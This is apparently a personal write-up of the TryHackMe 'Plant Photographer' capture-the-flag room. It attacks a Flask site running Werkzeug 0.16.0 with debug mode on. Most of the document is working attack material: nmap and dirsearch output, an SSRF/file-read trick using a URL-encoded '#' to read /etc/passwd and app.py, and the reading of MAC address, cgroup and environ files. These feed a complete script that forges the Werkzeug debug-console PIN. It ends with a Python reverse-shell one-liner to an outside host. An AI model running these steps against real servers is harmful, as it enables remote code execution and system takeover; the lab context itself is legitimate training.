# Plant Photographer
![1](1.png)
![2](2.png)

# solutions
![3](3.png)
Portfolio site as said in description. so first check i have done is source code and found,
![4](4.png)

```
http://10.48.150.235/download?server=secure-file-storage.com:8087&id=75482342
```

and check all request it send and found server details,
![5](5.png)

```
Werkzeug/0.16.0 Python/3.10.7
```

Next, let's try to download [resume](./download.pdf),
![6](6.png)

## nmap
```
nmap -p- -A -v 10.48.150.235
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-01 10:27 IST
Happy 29th Birthday to Nmap, may it live to be 129!
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 89:d1:b3:9c:49:f6:c2:54:4a:d2:d6:11:1a:16:02:1b (RSA)
|   256 df:97:90:f9:af:c3:9c:2c:a1:03:4b:d9:1e:ce:2b:85 (ECDSA)
|_  256 c3:cb:f0:95:20:1e:b8:0f:74:d0:69:3c:ed:22:27:c4 (ED25519)
80/tcp open  http    Werkzeug httpd 0.16.0 (Python 3.10.7)
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD
|_http-title: Jay Green
|_http-server-header: Werkzeug/0.16.0 Python/3.10.7
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 24.47 seconds
```

## dirsearch
```
$dirsearch -u http://10.48.150.235/ -e *

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: 1.png | HTTP method: GET | Threads: 25 | Wordlist size: 9481

Output File: /home/mayomacam/Documents/tryhackme/plant-photographer/reports/http_10.48.150.235/__26-09-01_10-27-21.txt

Target: http://10.48.150.235/

[10:27:21] Starting: 
[10:27:30] 200 -   48B  - /admin
[10:27:38] 200 -    2KB - /console
[10:27:40] 200 -   20B  - /download

Task Completed
```
## /console
![7](7.png)

need pin for use it. while this is `Werkzeug powered traceback interpreter and shell`.

## /download
![8](8.png)

This need file name to download it.

## Werkzeug/0.16.0 Python/3.10.7
The server banner Werkzeug/0.16.0 Python/3.10.7 indicates an outdated, high-risk environment. Werkzeug 0.16.0 is vulnerable to severe security issues, including Remote Code Execution (RCE) via the built-in debugger console and DoS attacks. There are 2 main for current use:
1. Werkzeug - 'Debug Shell' Command Execution 
![9](9.png)

2. CVE-2026-27199: Werkzeug Path Traversal Vulnerability

## http://10.48.150.235/download?server=secure-file-storage.com:8087&id=75482342
as python debugger is on, i tried to find faults to see debugs tracebacks,
![10](10.png)

And got our first flag.

## LFI
while searching for how to get mac address info, come accross this,
![11](11.png)
This if id is not empty then add `id.pdf`, otherwise no, so no id will be given.
![12](12.png)

This give more insight into backend code.
Next, let's try to drop that part of code using `')#`.
Didn't worked, next, try `#`, didnt worked.
![13](13.png)

Then check in burp that `#` there break link, so url encoded `#` into `%23`, and was able to read `/etc/passwd`.
![14](14.png)

Next, first check `/usr/src/app/app.py`,
![15](15.png)

```
import os
import pycurl
from io import BytesIO
from flask import Flask, send_from_directory, render_template, request, redirect, url_for, Response

app = Flask(__name__, static_url_path='/static')

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/admin")
def admin():
    if request.remote_addr == '127.0.0.1':
        return send_from_directory('private-docs', 'flag.pdf')
    return "Admin interface only available from localhost!!!"

@app.route("/download")
def download():
    file_id = request.args.get('id','')
    server = request.args.get('server','')

    if file_id!='':
        filename = str(int(file_id)) + '.pdf'

        response_buf = BytesIO()
        crl = pycurl.Curl()
        crl.setopt(crl.URL, server + '/public-docs-k057230990384293/' + filename)
        crl.setopt(crl.WRITEDATA, response_buf)
        crl.setopt(crl.HTTPHEADER, ['X-API-KEY: THM{Hello_Im_just_an_API_key}'])
        crl.perform()
        crl.close()
        file_data = response_buf.getvalue()

        resp = Response(file_data)
        resp.headers['Content-Type'] = 'application/pdf'
        resp.headers['Content-Disposition'] = 'attachment'
        return resp
    else:
        return 'No file selected... '

@app.route('/public-docs-k057230990384293/<path:path>')
def public_docs(path):
    return send_from_directory('public-docs', path)

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8087, debug=True)
```

With this code we know that, there are folder public-docs and private-docs, and only really localhost can send those or otherwise we know precies location of those directory.
So let's search for mac address for pin,

## flag2 - admin flag.
![18](18.png)
and download pdf file. and got flag.




## flag3 - /console
For console pin, can read the system's MAC address (/sys/class/net/eth0/address) and Machine ID (/etc/machine-id) to mathematically reverse-engineer the PIN.
### /sys/class/net/eth0/address
```
02:42:ac:14:00:02
```
![16](16.png)

```
# 02:42:ac:14:00:02 => 0x0242ac140002
>>> print(0x0242ac140002)
2485378088962
```

### /console - secret key
```
3PdXAfGnrLCOpompYp1q
```
![17](17.png)

### /proc/sys/kernel/random/boot_id
```
d60eaf25-e4e4-4174-b3b0-fbf41d8f4f28
```
![19](19.png)

### /proc/self/cgroup
![20](20.png)
```
12:freezer:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
11:perf_event:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
10:devices:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
9:blkio:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
8:pids:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
7:memory:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
6:cpuset:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
5:rdma:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
4:cpu,cpuacct:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
3:hugetlb:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
2:net_cls,net_prio:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
1:name=systemd:/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
0::/docker/77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca


77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
```

### /proc/self/environ

```
PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
HOSTNAME=77c09e05c4a9
LANG=C.UTF-8
GPG_KEY=A035C8C19219BA821ECEA86B64E628F8D684696D
PYTHON_VERSION=3.10.7
PYTHON_PIP_VERSION=22.2.2
PYTHON_SETUPTOOLS_VERSION=63.2.0
PYTHON_GET_PIP_URL=https://github.com/pypa/get-pip/raw/5eaac1050023df1f5c98b173b248c260023f2278/public/get-pip.py
PYTHON_GET_PIP_SHA256=5aefe6ade911d997af080b315ebcb7f882212d070465df544e1175ac2be519b4
HOME=/root
WERKZEUG_SERVER_FD=3
WERKZEUG_RUN_MAIN=true
```





### https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/werkzeug.html
using this, let's generate-pin, what more need is `/usr/local/lib/python3.10/site-packages/flask/app.py`, while only user is `root` so application is running as root.
and run this,
```
import hashlib
from itertools import chain
probably_public_bits = [
    'admin',  # username
    'flask.app',  # modname
    'Flask',  # getattr(app, '__name__', getattr(app.__class__, '__name__'))
    '/usr/local/lib/python3.10/site-packages/flask/app.py'  # getattr(mod, '__file__', None),
]

private_bits = [
    '2485378088962',  # str(uuid.getnode()),  /sys/class/net/ens33/address
    # Machine Id: /etc/machine-id + /proc/sys/kernel/random/boot_id + /proc/self/cgroup
    # '45bfe11eea77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca'
    # /proc/self/cgroup
    '77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca'
]

h = hashlib.md5()  # Changed in https://werkzeug.palletsprojects.com/en/2.2.x/changes/#version-2-0-0
# h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
# h.update(b'cookiesalt')
h.update(b'shittysalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

and got code;
```
python final.py 
110-688-511
```
and got console access.
![22](22.png)

## root
after getting console first check for files,
```
>>> os.listdir(".")
['requirements.txt', 'Dockerfile', 'templates', 'public-docs', 'private-docs', 'static', 'app.py', 'flag-982374827648721338.txt']
```

and found flag file. Next, reverse shell,
```
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.136.7",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"])
```

Used this to get reverse shell, and got flag.






